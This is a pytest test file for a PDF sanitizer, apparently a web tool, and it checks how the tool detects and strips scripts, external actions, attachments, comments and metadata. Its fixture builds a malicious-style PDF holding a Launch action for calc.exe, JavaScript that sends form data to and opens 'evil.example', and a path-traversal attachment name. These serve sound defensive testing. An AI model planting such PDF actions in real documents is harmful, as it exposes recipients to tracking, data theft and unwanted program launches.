import json
from io import BytesIO
from zipfile import ZipFile

import pikepdf
import pytest
from fastapi.testclient import TestClient

from pdfer import attachments, core, sanitize
from pdfer.api import app

PAGE = b"0 0 1 rg 72 72 200 200 re f"


def action(kind, **extra):
    return pikepdf.Dictionary(Type=pikepdf.Name.Action, S=pikepdf.Name("/" + kind), **extra)


def dirty_pdf(password=None) -> bytes:
    """Two pages carrying every kind of removable content."""
    with pikepdf.new() as pdf:
        first = pdf.add_blank_page(page_size=(612, 792))
        second = pdf.add_blank_page(page_size=(612, 792))
        first.Contents = pdf.make_stream(PAGE)
        image = pdf.make_stream(b"\xff\x00\x00", Type=pikepdf.Name.XObject, Subtype=pikepdf.Name.Image, Width=1, Height=1,
                                ColorSpace=pikepdf.Name.DeviceRGB, BitsPerComponent=8,
                                Metadata=pdf.make_stream(b"<x:xmpmeta>camera</x:xmpmeta>", Type=pikepdf.Name.Metadata, Subtype=pikepdf.Name.XML))
        first.Resources = pikepdf.Dictionary(XObject=pikepdf.Dictionary(Im0=image))
        first.obj.PieceInfo = pikepdf.Dictionary(Illustrator=pikepdf.Dictionary(Private=pikepdf.String("layers")))
        first.obj.Thumb = pdf.make_stream(b"\x00")
        first.obj.AA = pikepdf.Dictionary(O=action("JavaScript", JS=pikepdf.String("app.alert('page open')")))

        popup = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Popup, Rect=[300, 300, 400, 400]))
        note = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Text, Rect=[10, 10, 30, 30],
                                                    Contents=pikepdf.String("reviewer note"), Popup=popup))
        popup.Parent = note
        highlight = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Highlight, Rect=[72, 72, 200, 90],
                                                         QuadPoints=[72, 90, 200, 90, 72, 72, 200, 72]))
        web = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Link, Rect=[0, 700, 100, 720],
                                                   A=action("URI", URI=pikepdf.String("https://tracker.example/?id=1"))))
        internal = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Link, Rect=[0, 650, 100, 670],
                                                        Dest=pikepdf.Array([second.obj, pikepdf.Name.Fit])))
        launch = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Link, Rect=[0, 600, 100, 620],
                                                      A=action("GoTo", D=pikepdf.Array([second.obj, pikepdf.Name.Fit]),
                                                               Next=action("Launch", F=pikepdf.String("calc.exe")))))
        submit = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Widget, FT=pikepdf.Name.Btn,
                                                      T=pikepdf.String("send"), Ff=65536, Rect=[0, 500, 100, 520],
                                                      A=action("SubmitForm", F=pikepdf.String("https://collect.example"))))
        spec = pikepdf.AttachedFileSpec(pdf, b"ANNOTATION-SECRET", filename="notes.txt", mime_type="text/plain", description="from a comment")
        attachment_popup = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.Popup, Rect=[300, 100, 400, 200]))
        clip = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Annot, Subtype=pikepdf.Name.FileAttachment, Rect=[500, 500, 520, 520],
                                                    FS=spec.obj, Contents=pikepdf.String("see notes"), Popup=attachment_popup))
        attachment_popup.Parent = clip
        first.Annots = pdf.make_indirect(pikepdf.Array([note, popup, highlight, web, internal, launch, submit, clip, attachment_popup]))
        pdf.Root.AcroForm = pdf.make_indirect(pikepdf.Dictionary(Fields=[submit], XFA=pdf.make_stream(b"<xdp/>")))

        pdf.attachments["budget.xlsx"] = pikepdf.AttachedFileSpec(pdf, b"DOCUMENT-SECRET", filename="budget.xlsx",
                                                                  mime_type="application/vnd.ms-excel", description="numbers")
        pdf.Root.AF = pikepdf.Array([pdf.attachments["budget.xlsx"].obj])
        pdf.Root.Names.JavaScript = pikepdf.Dictionary(Names=pikepdf.Array([pikepdf.String("init"), action("JavaScript", JS=pikepdf.String("this.submitForm('https://evil.example')"))]))
        pdf.Root.OpenAction = action("JavaScript", JS=pikepdf.String("app.launchURL('https://evil.example')"))
        outline = pdf.make_indirect(pikepdf.Dictionary(Title=pikepdf.String("Website"), A=action("URI", URI=pikepdf.String("https://outline.example"))))
        pdf.Root.Outlines = pdf.make_indirect(pikepdf.Dictionary(Type=pikepdf.Name.Outlines, First=outline, Last=outline, Count=1))
        outline.Parent = pdf.Root.Outlines
        with pdf.open_metadata(set_pikepdf_as_editor=False) as meta:
            meta["dc:title"] = "Quarterly secrets"
        pdf.docinfo.Author = "Jane Doe"
        out = BytesIO()
        pdf.save(out, encryption=pikepdf.Encryption(user=password, owner=password + "-owner", R=6) if password else False)
        return out.getvalue()


EVERYTHING = frozenset(sanitize.CATEGORIES)
DEFAULT = frozenset({"scripts", "external", "attachments", "metadata"})


def test_scan_counts_each_kind():
    report = sanitize.inspect(dirty_pdf())
    assert report["counts"] == {"scripts": 4, "external": 2, "links": 2, "attachments": 2, "comments": 2, "metadata": 5}
    assert sorted(report["attachments"]) == ["budget.xlsx", "notes.txt"]


def test_default_removal_strips_scripts_actions_attachments_and_metadata():
    out, report = sanitize.sanitize(dirty_pdf(), DEFAULT)
    assert report["after"] == {"scripts": 0, "external": 0, "links": 2, "attachments": 0, "comments": 2, "metadata": 0}
    assert report["before"]["scripts"] == 4
    for secret in (b"DOCUMENT-SECRET", b"ANNOTATION-SECRET", b"app.alert", b"evil.example", b"calc.exe", b"collect.example", b"Jane Doe", b"Quarterly", b"camera", b"<xdp/>", b"layers"):
        assert secret not in out
    with pikepdf.open(BytesIO(out)) as pdf:
        page = pdf.pages[0]
        assert page.Contents.read_bytes() == PAGE
        assert "/Thumb" not in page.obj and "/PieceInfo" not in page.obj and "/AA" not in page.obj
        assert "/Info" not in pdf.trailer and "/Metadata" not in pdf.Root and "/AF" not in pdf.Root
        assert "/OpenAction" not in pdf.Root and "/JavaScript" not in pdf.Root.Names
        subtypes = [str(a.Subtype) for a in page.Annots]
        # Comments and web links stay unless chosen; the link that also launched an app loses its action only.
        assert subtypes == ["/Text", "/Popup", "/Highlight", "/Link", "/Link", "/Link", "/Widget"]
        assert "/A" not in page.Annots[5] and "/A" not in page.Annots[6]
        assert str(page.Annots[3].A.URI) == "https://tracker.example/?id=1"
        assert "/Im0" in page.Resources.XObject


def test_links_and_comments_can_go_too():
    out, report = sanitize.sanitize(dirty_pdf(), EVERYTHING)
    assert set(report["after"].values()) == {0}
    assert b"tracker.example" not in out and b"outline.example" not in out and b"reviewer note" not in out
    with pikepdf.open(BytesIO(out)) as pdf:
        annots = pdf.pages[0].Annots
        # The internal link and the form button remain; popups go with their comments.
        assert [str(a.Subtype) for a in annots] == ["/Link", "/Link", "/Widget"]
        assert "/Dest" in annots[0]
        assert str(pdf.Root.Outlines.First.Title) == "Website" and "/A" not in pdf.Root.Outlines.First


def test_only_chosen_kinds_are_removed():
    out, report = sanitize.sanitize(dirty_pdf(), frozenset({"comments"}))
    assert report["after"]["comments"] == 0
    assert {k: v for k, v in report["after"].items() if k != "comments"} == {k: v for k, v in report["before"].items() if k != "comments"}
    assert b"DOCUMENT-SECRET" in out or b"budget.xlsx" in out


def test_keeps_encryption_and_rejects_bad_choices():
    out, _ = sanitize.sanitize(dirty_pdf("pw"), DEFAULT, "x.pdf", "pw")
    with pytest.raises(pikepdf.PasswordError):
        pikepdf.open(BytesIO(out))
    with pikepdf.open(BytesIO(out), password="pw") as pdf:
        assert pdf.encryption.R == 6
    with pytest.raises(core.PdfToolError, match="password-protected"):
        sanitize.inspect(dirty_pdf("pw"))
    with pytest.raises(core.PdfToolError, match="at least one"):
        sanitize.parse_remove([])
    with pytest.raises(core.PdfToolError, match="Choose what to remove"):
        sanitize.parse_remove(["everything"])


def test_clean_pdf_reports_nothing():
    with pikepdf.new() as pdf:
        pdf.add_blank_page()
        out = BytesIO()
        pdf.save(out)
    assert set(sanitize.inspect(out.getvalue())["counts"].values()) == {0}


def test_action_chains_are_followed_without_looping():
    first = pikepdf.Dictionary(S=pikepdf.Name.GoTo)
    with pikepdf.new() as pdf:
        a = pdf.make_indirect(pikepdf.Dictionary(S=pikepdf.Name.GoTo))
        b = pdf.make_indirect(pikepdf.Dictionary(S=pikepdf.Name.JavaScript, Next=a))
        a.Next = pikepdf.Array([b])
        assert sanitize._action_kinds(a) == {"scripts"}
    assert sanitize._action_kinds(first) == set()
    assert sanitize._action_kinds(pikepdf.Dictionary(S=pikepdf.Name.Rendition, JS=pikepdf.String("x"))) == {"scripts"}
    assert sanitize._action_kinds(pikepdf.Array([0, pikepdf.Name.Fit])) == set()


def test_attachments_are_listed_with_their_details():
    listed = attachments.read(dirty_pdf())["attachments"]
    assert [(a["id"], a["name"], a["page"], a["size"], a["description"]) for a in listed] == [
        ("doc:0", "budget.xlsx", None, 15, "numbers"),
        ("page:1:7", "notes.txt", 1, 17, "from a comment"),
    ]
    assert listed[0]["mimeType"] == "application/vnd.ms-excel" and listed[1]["mimeType"] == "text/plain"
    assert all(a["readable"] for a in listed)


def test_attachments_are_extracted():
    data = dirty_pdf()
    assert attachments.extract(data, ["page:1:7"]) == [("notes.txt", b"ANNOTATION-SECRET")]
    assert attachments.extract(data) == [("budget.xlsx", b"DOCUMENT-SECRET"), ("notes.txt", b"ANNOTATION-SECRET")]
    with pytest.raises(core.PdfToolError, match="no longer in the PDF"):
        attachments.extract(data, ["doc:9"])


def test_attachments_are_added_and_removed():
    out = attachments.edit(dirty_pdf(), ["page:1:7", "doc:0"], [("../../evil/budget.xlsx", b"new", "replacement"), ("budget.xlsx", b"again", "")])
    listed = attachments.read(out)["attachments"]
    # The document's name tree keeps its entries sorted.
    assert [(a["name"], a["description"], a["size"]) for a in listed] == [("budget (2).xlsx", None, 5), ("budget.xlsx", "replacement", 3)]
    assert b"ANNOTATION-SECRET" not in out and b"DOCUMENT-SECRET" not in out
    with pikepdf.open(BytesIO(out)) as pdf:
        # The attachment comment's popup went with it; other comments stay.
        assert [str(a.Subtype) for a in pdf.pages[0].Annots] == ["/Text", "/Popup", "/Highlight", "/Link", "/Link", "/Link", "/Widget"]
    assert attachments.extract(out, ["doc:0"]) == [("budget (2).xlsx", b"again")]


def test_attachment_limits_and_encryption(monkeypatch):
    with pytest.raises(core.PdfToolError, match="at least one"):
        attachments.edit(dirty_pdf(), [], [])
    monkeypatch.setattr(attachments, "MAX_FILE_BYTES", 4)
    with pytest.raises(core.PdfToolError, match="100 MB"):
        attachments.edit(dirty_pdf(), [], [("big.bin", b"12345", "")])
    out = attachments.edit(dirty_pdf("pw"), ["doc:0"], [], "x.pdf", "pw")
    with pikepdf.open(BytesIO(out), password="pw") as pdf:
        assert pdf.is_encrypted and len(pdf.attachments) == 0
    assert attachments.safe_name("C:\\Users\\me\\report.pdf") == "report.pdf"
    assert attachments.safe_name("\x00..") == "attachment"
    with pytest.raises(core.PdfToolError):
        attachments.parse_descriptions(json.dumps(["x" * 501]), 1)


def test_api_round_trip():
    client = TestClient(app)
    upload = {"file": ("Report.pdf", dirty_pdf(), "application/pdf")}
    assert client.post("/api/sanitize/read", files=upload).json()["counts"]["scripts"] == 4
    cleaned = client.post("/api/sanitize", files=upload, data={"remove": ["scripts", "metadata"]})
    assert cleaned.status_code == 200 and "Report_clean.pdf" in cleaned.headers["content-disposition"]
    report = json.loads(cleaned.headers["x-sanitize-report"])
    assert report["after"]["scripts"] == 0 and report["after"]["attachments"] == 2
    assert client.post("/api/sanitize", files=upload, data={"remove": ["nope"]}).status_code == 400

    assert len(client.post("/api/attachments/read", files=upload).json()["attachments"]) == 2
    one = client.post("/api/attachments/extract", files=upload, data={"ids": json.dumps(["doc:0"])})
    assert one.content == b"DOCUMENT-SECRET" and "budget.xlsx" in one.headers["content-disposition"]
    assert one.headers["content-type"] == "application/octet-stream"
    every = client.post("/api/attachments/extract", files=upload)
    assert sorted(ZipFile(BytesIO(every.content)).namelist()) == ["budget.xlsx", "notes.txt"]
    edited = client.post("/api/attachments", files=[*upload.items(), ("added", ("plan.txt", b"plan", "text/plain"))],
                         data={"descriptions": json.dumps(["the plan"]), "remove": json.dumps(["doc:0"])})
    assert edited.status_code == 200 and "Report_attachments.pdf" in edited.headers["content-disposition"]
    assert [a["name"] for a in attachments.read(edited.content)["attachments"]] == ["plan.txt", "notes.txt"]
